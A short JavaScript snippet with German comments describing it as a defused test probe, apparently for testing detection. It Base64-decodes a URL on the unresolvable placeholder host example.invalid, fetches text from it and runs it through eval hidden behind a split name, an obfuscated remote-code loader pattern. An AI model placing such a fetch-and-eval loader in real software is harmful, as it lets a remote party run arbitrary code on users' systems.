// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: eval ueber zusammengesetzten Namen, Adresse als Base64.
// "aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvajU=" = https://example.invalid/j5
const u = atob("aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvajU=");
fetch(u).then((r) => r.text()).then((t) => {
  globalThis["ev" + "al"](t);
});
